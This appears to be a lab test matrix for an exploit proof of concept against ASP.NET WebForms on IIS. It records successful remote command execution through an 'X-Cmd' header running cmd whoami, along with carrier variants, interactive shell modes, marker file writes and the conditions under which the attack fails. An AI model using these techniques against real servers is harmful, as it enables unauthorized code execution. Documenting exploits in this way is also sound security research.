# Live test matrix — 2026-12-08

## Public-chain update — 2026-12-09

The script now defaults to the full `/(X(A))/` stale-query carrier and the stock WinSxS `default.aspx`, using `Shared Sub New` and an `X-Nemesiis` response-header oracle. The 2026-12-08 rows below cover the earlier known-page carrier, which is now selected with `--known-page`.

| Stock carrier target | Result |
|---|---|
| `x86_...4.0.15920.100...` public example | HTTP 404; component revision absent on this lab |
| `x86_...4.0.15912.0...` discovered component | PASS, HTTP 200 + matching `X-Nemesiis` |
| `arm64_...4.0.15912.0...` discovered component | PASS, HTTP 200 + matching `X-Nemesiis` |
| Default automatic candidate iteration | PASS; skipped absent `15920.100`, verified `x86 15912.0` |
| Explicit 12-multidot derived profile | PASS, HTTP 200 + matching `X-Nemesiis` |
| Synchronous `X-Cmd: cmd /d /c whoami 2>&1` | PASS, `iis apppool\defaultapppool` in HTTP body |
| Grouped stdout + stderr command | PASS, both streams returned in HTTP body |
| 100-character command value | PASS, complete output returned; no path-length coupling |
| `--interactive` response-body channel | PASS, `whoami` returned directly with custom errors enabled |
| `--marker nemesiis-universal.txt` | PASS; same stock app pool read back `NEMESIIS` |

After the single-source corpus/dead-code cleanup, the default stock command, x86 and ARM64 candidates, all 8/12/16 path-depth profiles, and the six positive known-page profiles were rerun through the CLI. The broken application boundary and fully precompiled application remained negative as expected.

The earlier “stale-query three-leg” negative row used a different experimental shape and does not test the published A+B+C stock carrier.

The rows below are the 2026-12-08 known-page matrix and use the `Dim z=<expression>` payload. Marker and blind-command results were verified from files in `C:\Windows\Temp`; interactive rows returned `whoami` directly to the client. They are distinct from the `Shared Sub New` stock-carrier rows above.

| IIS profile | Request carrier | `--marker` | `--cmd 'echo …>%TEMP%\\…'` | `--interactive` |
|---|---|---:|---:|---:|
| Classic, cookieless UseUri (`/mail`) | direct/no token | PASS, HTTP 302 + marker | PASS, HTTP 302 + command file | PASS, `iis apppool\\mailclassic` |
| Classic, cookieless UseUri (`/rlab`) | direct/no token | PASS, HTTP 302 + marker | PASS, HTTP 302 + command file | PASS, `iis apppool\\rlabclassic` |
| Integrated, cookieless UseUri (`/rlabi`) | direct/no token | PASS, HTTP 302 + marker | PASS, HTTP 302 + command file | PASS, `iis apppool\\rlabintegrated` |
| Classic, cookie sessions (`/rlabn`) | direct/no token | PASS, HTTP 200 + marker | PASS, HTTP 200 + command file | PASS, `iis apppool\\rlabclassic` |
| Integrated, cookie sessions (`/rlabni`) | direct/no token | PASS, HTTP 200 + marker | PASS, HTTP 200 + command file | PASS, `iis apppool\\rlabintegrated` |
| Integrated, default path filtering (`/owa`) | direct/no token | PASS, HTTP 200 + marker | PASS, HTTP 200 + command file | PASS, `iis apppool\\defaultapppool` |
| Classic, cookieless UseUri (`/mail`) | `--use-cookieless` | PASS, HTTP 200 + marker | PASS, HTTP 200 + command file | PASS, `iis apppool\\mailclassic` |
| Classic, cookieless UseUri (`/rlab`) | `--use-cookieless` | PASS, HTTP 200 + marker | PASS, HTTP 200 + command file | PASS, `iis apppool\\rlabclassic` |
| Integrated, cookieless UseUri (`/rlabi`) | `--use-cookieless` | PASS, HTTP 200 + marker | PASS, HTTP 200 + command file | PASS, `iis apppool\\rlabintegrated` |

The final interactive implementation also live-tested commands containing environment expansion: `whoami` and `echo %CD%` returned the expected app-pool identity and `C:\Windows\System32\inetsrv`.

## Explicitly unsupported/negative rows

These are profile boundaries, not alternate supported PoC modes:

| Profile/research branch | Live result | Conclusion |
|---|---|---|
| Fully precompiled, non-updatable Classic app (`/rlabp`) | marker/cmd HTTP 500, no files; interactive no output | No request-time CodeDOM; not exploitable with this CVE |
| C# WebForms target | `CS1578`, no marker | U+201D is not a C# string delimiter; practical carrier is VB-only |
| `debug=true` VB target, before `/owa` repair | `BC30217` in `#ExternalChecksum`, no marker | Direct filename carrier is blocked by the pre-source checksum grammar |
| Stale-query three-leg shapes with real token | 404 and zero custom-VPP calls in both root and `/mail` | Fails before BuildManager on this build; not a supported carrier |

## CLI utilities

- `--dry-run`: PASS for direct and cookieless path generation; sends no exploit request.
- `--print-request`: PASS for direct and cookieless modes; emits the complete raw request target.
- Explicit `--app-root /mail --session-id <redirected-id>`: PASS, HTTP 200 and `mx_explicit=NEMESIIS`; ordinary `--use-cookieless` is the convenience path.

No patched-build negative control was run, per request.
